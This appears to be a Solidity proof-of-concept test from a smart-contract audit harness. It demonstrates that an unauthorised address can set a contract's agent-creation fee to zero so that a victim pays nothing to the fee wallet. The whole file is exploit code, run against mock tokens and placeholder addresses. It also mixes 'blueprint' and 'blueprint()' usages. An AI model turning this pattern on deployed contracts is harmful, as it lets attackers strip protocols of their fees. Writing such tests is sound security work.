// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9002_L05b1_r2 is ExhibitHarness {
    address internal attacker = address(0xBEEF);
    address internal victim = address(0xCAFE);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 10e18);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint()), type(uint256).max);
    }

    function bluePrint() private view returns (address) {
        return address(blueprint);
    }

    function _toggle(uint256 val, string memory label) private {
        bytes memory data = abi.encodeWithSignature(
            "setCreateAgentTokenCost(address,uint256)", address(mockToken), val
        );
        bool ok = _bypass(label, address(blueprint), data);
        assertTrue(ok, "bypass failed: unauthorized setCreateAgentTokenCost");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();

        _victim(victim);
        _attacker(attacker);
        _protocol(blueprint.feeCollectionWalletAddress());
        _measureToken(address(mockToken));

        // Attacker toggles cost through max, dust, then zero
        _toggle(type(uint256).max, "unauthSetCostMax");
        _toggle(uint256(1), "unauthSetCostDust");
        _toggle(uint256(0), "unauthSetCostZero");

        assertEq(blueprint.paymentOpCostMp(address(mockToken), "create_agent"), 0, "cost not zeroed");

        // Victim creates an agent; should pay 100e18 but pays 0 due to attacker zeroing cost
        bytes32 pid = keccak256("victim-project");
        vm.prank(victim);
        blueprint.createAgentWithToken(pid, "proposal", address(0), "https://server", address(mockToken));

        assertEq(
            mockToken.balanceOf(blueprint.feeCollectionWalletAddress()),
            0,
            "fee wallet should have received 100e18 but got 0"
        );
    }
}
